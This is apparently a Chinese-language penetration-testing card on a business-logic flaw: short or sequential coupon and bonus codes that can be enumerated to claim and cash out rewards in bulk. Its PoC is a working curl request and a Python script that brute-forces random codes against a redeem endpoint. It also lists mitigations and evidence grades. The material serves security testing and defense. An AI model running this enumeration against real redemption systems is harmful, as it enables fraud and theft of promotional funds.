---
title: 券码 / 彩金码可枚举（批量领取与套现）
cve: 无（业务逻辑）
severity: high
cvss: 8.3
product: 自研活动/兑换码系统
versions: 任意
ports: 80, 443
keywords: 券码, 彩金, 兑换, 枚举, coupon, 领取
entry: /api/coupon/redeem  /api/promo/exchange
verified: false
sources: 公开资料整理（业务逻辑类，无 CVE）
---

## 指纹


```
POST /api/coupon/redeem {"code":"ABCD1234"}
GET  /api/promo/list
```

## 前置条件


- 普通会员；码长度短或有序（6-8 位字母数字）。

## PoC


```bash
# 1) 先试自己的码，确认响应差异（成功/已用/不存在）
curl -s -X POST https://target/api/coupon/redeem -H "Authorization: Bearer <t>" \
  -H 'Content-Type: application/json' -d '{"code":"AAAA0001"}'

# 2) 小字典枚举（限速，先 200 个证明可行性）
python3 - <<'PY'
import requests, random, string
t="https://target"; tk="<token>"
ok=[]
for _ in range(200):
    code=''.join(random.choices(string.ascii_uppercase+string.digits, k=8))
    r=requests.post(f"{t}/api/coupon/redeem", json={"code":code},
                    headers={"Authorization":f"Bearer {tk}"}, timeout=5)
    if r.status_code==200 and '"code":0' in r.text: ok.append((code, r.text[:80]))
print(len(ok), ok[:3])
PY
# 判定：出现成功领取 = 命中（并发会更快）
```

## 利用步骤


1. 先看码规则（长度/字符集/是否连续）；
2. 200 次小样本证明可枚举，别大规模刷；
3. 命中后换算金额，写清"可批量套现"的危害；
4. 证据：成功码 + 领取响应 + 余额变化。

## 修复与缓解


- 码长 ≥12 随机 + 一次性 + 绑定活动与用户；领取失败计数与限速；
- 兑换接口加行为风控（同 IP/设备高频拒绝）。

## 参考


- OWASP WSTG-BUSL-04；CWE-799。

## 判据检查表（从正文抽取）


| 可观测点 | 说明 |
|---|---|
| for _ in range(200): | 见正文对应段落 |
| if r.status_code==200 and '"code":0' in r.text: ok.append((code, r.text[:80])) | 见正文对应段落 |
| 2. 200 次小样本证明可枚举，别大规模刷； | 见正文对应段落 |
| 3. 命中后换算金额，写清"可批量套现"的危害； | 见正文对应段落 |
| 4. 证据：成功码 + 领取响应 + 余额变化。 | 见正文对应段落 |
| 码长 ≥12 随机 + 一次性 + 绑定活动与用户；领取失败计数与限速； | 见正文对应段落 |

## 证据与定级（通用口径）


| 证据 | 等级 | 说法 |
|---|---|---|
| 仅版本/指纹不符 | L2 | 疑似，不入结论 |
| 单条判据可复现（一次请求/命令） | L3 | 存在缺陷 |
| 取到他人数据或资金状态变化（1–2 条样例） | L4 | 可举证 |
| 取得可重复业务效果（到账/发货/登录/出款） | L5 | 可利用 |
